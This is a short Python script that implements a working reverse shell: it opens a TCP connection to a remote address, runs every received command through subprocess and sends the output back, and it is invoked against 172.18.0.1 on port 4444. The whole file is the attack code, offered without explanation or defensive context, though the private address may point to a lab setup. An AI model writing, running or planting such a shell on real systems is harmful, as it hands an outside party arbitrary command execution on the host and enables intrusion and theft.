import socket
import subprocess

def create_reverse_shell(server_ip, server_port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((server_ip,server_port))
    while True:
        command = s.recv(1024).decode('utf-8')
        if command.lower() == 'exit':
            break
        output = subprocess.getoutput(command)
        s.send(output.encode('utf-8'))
    s.close()

create_reverse_shell('172.18.0.1', 4444)
